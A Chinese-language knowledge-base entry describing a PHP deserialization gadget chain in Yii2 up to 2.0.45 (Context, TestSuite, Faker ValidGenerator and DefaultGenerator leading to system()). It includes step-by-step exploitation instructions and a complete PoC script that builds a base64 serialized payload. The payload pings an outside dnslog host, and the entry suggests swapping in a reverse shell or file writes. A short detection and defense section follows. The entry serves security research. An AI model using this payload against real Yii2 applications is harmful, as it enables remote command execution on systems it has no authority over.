---
id: web-php-deserialization-yii2-context-testsuite-faker-validgenerator-system
title: Yii2 <=2.0.45 POP 链：Context::__destruct 触发 TestSuite::getIterator → ValidGenerator::__call，DefaultGenerator 回值 + call_user_func(validator) 执行 system
type: scenario
domain: web
path: web/php/deserialization
technique: yii2-context-testsuite-faker-validgenerator-system
tags:
- php
- deserialization
- pop-chain
- yii2
- phpunit
- faker
- call-user-func
- rce
cve: []
severity: high
confidence: high
affected_versions: Yii2 <= 2.0.45
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:34:45+08:00'
  notes: 已对照原文与图片核对：同一 Context/TestSuite 触发链，ValidGenerator::__call 的 do/while call_user_func_array([generator,name])+call_user_func(validator,res) 与源码截图 17 一致，DefaultGenerator 回值图 18、dnslog 记录图 19 印证；PoC 与原文 exp 相同；affected_versions 依原文版本限制 <=2.0.45 保留；与 Laravel832 ImportConfigurator 及 Yii2 CVE-2020-15148 链触发不同，非重复；未实际复现环境
url: /docs/web/php/deserialization/web-php-deserialization-yii2-context-testsuite-faker-validgenerator-system/
draft: false
kb_aliases:
- Yii2 反序列化链之二
- Context __destruct
- TestSuite getIterator
- ValidGenerator __call
- DefaultGenerator 任意返回值
- call_user_func validator
- 反序列化 dnslog 外带
---

## 一句话结论

同一 Yii2 发行包触发链（`Context::__destruct` 遍历 `TestSuite` → `getIterator()` 调 `iteratorFilter->factory(...)`）在 Yii2 <=2.0.45 下可把中间层换成 `Faker\ValidGenerator`：其 `__call()` 先经 `DefaultGenerator::__call()` 拿到任意返回值 `$res`，再在 `while (!call_user_func($this->validator, $res))` 中以 `validator=system`、`res=命令` 执行任意命令——不需要 eval 型 sink，也不受 `Generator::__wakeup` 清空 `formatters` 的影响。

## 原理

- **触发链复用**：`SebastianBergmann\RecursionContext\Context::__destruct()` 的 `foreach ($this->arrays ...)` 遍历实现了 `IteratorAggregate` 的 `PHPUnit\Framework\TestSuite` 会调用 `TestSuite::getIterator()`；其中 `$iterator = $this->iteratorFilter->factory($iterator, $this);` 对可控的 `iteratorFilter` 调用不存在的 `factory()` 方法。
- **ValidGenerator::__call 的两段回调**：`Faker\ValidGenerator::__call($name, $arguments)` 在一个 `do {...} while (!call_user_func($this->validator, $res));` 循环中执行：
  1. `$res = call_user_func_array([$this->generator, $name], $arguments);`——`generator` 设为 `Faker\DefaultGenerator`，其 `__call()` 直接 `return $this->default;`，于是 `$res` 完全可控（本例为命令字符串）；
  2. `call_user_func($this->validator, $res)`——`validator` 可控为函数名 `system`，于是 `system($res)` 执行命令；`system` 返回最后一行输出（真值）时循环退出，`maxRetries` 设大值避免提前抛 `OverflowException`。
- **与另一条链的差异**：`ValidGenerator` 自身没有 `__wakeup` 置空逻辑，`default`/`validator` 反序列化后即可用；这条链的执行原语是「任意单参函数调用」而不是 `MockClass::generate` 的 `eval`，因此不受 Faker 后续给 `Generator` 增加 `__wakeup` 的影响，原文给出独立的版本上限（<=2.0.45，由发行包内 vendor 组合变化决定）。
- **外带验证**：命令执行无回显时用 `ping <随机子域>.dnslog 域名`，在 dnslog 平台看到解析记录即证明代码执行（原文复现方式）。

## 触发条件

- Yii2 <= 2.0.45 的发行包（含 fakerphp/faker 的 `ValidGenerator`/`DefaultGenerator`、phpunit 的 `TestSuite`、sebastian/recursion-context 的 `Context`）；原文以本地部署的 Yii2 basic 应用 + `unserialize(base64_decode($_GET['input']))` 入口复现，PHP 7.3.4。
- 应用存在对不可信数据的 `unserialize()` 入口。
- `Context::$arrays`、`TestSuite::$iteratorFilter`、`ValidGenerator::$generator/$validator/$maxRetries`、`DefaultGenerator::$default` 均可由序列化数据赋值（`ValidGenerator`/`DefaultGenerator` 的属性为 protected，按 PHP 序列化规则仍可控）。

## 利用步骤

1. 确认目标 vendor 中存在 `Faker\ValidGenerator`、`Faker\DefaultGenerator`、`PHPUnit\Framework\TestSuite`、`SebastianBergmann\RecursionContext\Context`，且版本满足原文标注的 Yii2 <=2.0.45。
2. 构造对象图：`Context.arrays = TestSuite`；`TestSuite.iteratorFilter = ValidGenerator(generator=DefaultGenerator(default=命令), validator='system', maxRetries=99999999)`。
3. 序列化并 base64，经 `unserialize()` 入口传入。
4. 析构时 `TestSuite::getIterator()` 执行 `$iteratorFilter->factory($iterator, $this)` → `ValidGenerator::__call('factory', [...])` → `DefaultGenerator::__call()` 返回命令 → `call_user_func('system', 命令)`。
5. 用 `ping <随机子域>.dnslog` 验证执行；把命令换成反弹 shell/写文件等完成利用。

## PoC

原文 exp（Yii2 <=2.0.45，PHP 7.3.4，dnslog 验证）：

```php
<?php
namespace Faker {
    class DefaultGenerator {
        protected $default;
        function __construct($argv) { $this->default = $argv; }
    }
    class ValidGenerator {
        protected $generator;
        protected $validator;
        protected $maxRetries;
        function __construct($command, $argv) {
            $this->generator = new DefaultGenerator($argv);
            $this->validator = $command;
            $this->maxRetries = 99999999;
        }
    }
}
namespace PHPUnit\Framework {
    class TestSuite { public $iteratorFilter; }
}
namespace SebastianBergmann\RecursionContext {
    final class Context { public $arrays; }
    $a = new Context();
    $a->arrays = new \PHPUnit\Framework\TestSuite();
    $a->arrays->iteratorFilter = new \Faker\ValidGenerator("system", "ping 3c9df2b0.log.dnslog.sbs.");
    echo base64_encode(serialize($a));
}
```

执行后 dnslog 平台出现 `3c9df2b0.log.dnslog.sbs` 的解析记录即成功。

## 变体与关联

- 同触发链的 eval 版本（Yii2 <=2.0.39）：`iteratorFilter` 换成 `Faker\Generator`，`formatters` 回调到 `MockClass::generate` 的 eval，见 [[web-php-deserialization-yii2-context-testsuite-faker-generator-mockclass-eval]]。
- 同中段不同触发：Laravel 8.32 用 `Symfony ImportConfigurator::__destruct` 触发 `ValidGenerator::__call → DefaultGenerator` 到 `system`，见 [[web-php-deserialization-laravel832-importconfigurator-validgenerator-call-user-func-system]]；Laravel 5.1/5.7 等也有各自触发链（[[web-php-deserialization-laravel51-windowspipes-view-validgenerator-system]]、[[web-php-deserialization-laravel57-validgenerator-pendingcommand-run-trigger]]）。
- 同中段换 sink：`validator=[EvalLoader,'load']` 可把 ValidGenerator 链落到 eval，见 [[web-php-deserialization-laravel832-importconfigurator-validgenerator-evalloader-eval]]。
- Yii2 CVE-2020-15148 原链（BatchQueryResult → Generator → CreateAction）与本链触发/中段均不同，见 [[web-php-deserialization-yii2-cve-2020-15148-batchqueryresult-faker-createaction]]。

## 检测与防御

- 根本防御：不对不可信输入 `unserialize()`；需要对象序列化时用 `allowed_classes` 白名单。
- 依赖治理：生产移除 dev 依赖（phpunit/faker），升级 Yii2 发行包；对 Faker 相关类做 gadget 黑名单监控。
- 检测（分析侧）：对象图出现 `SebastianBergmann\RecursionContext\Context` + `PHPUnit\Framework\TestSuite` + `Faker\ValidGenerator` 组合，且 `validator` 为函数名字符串、`default` 为命令样式字符串，高度可疑。
- 检测（运行时）：`call_user_func` 以可控字符串为函数名执行（尤其 `system`/`exec`/`passthru`）；配合 DNS 外带监控异常解析。
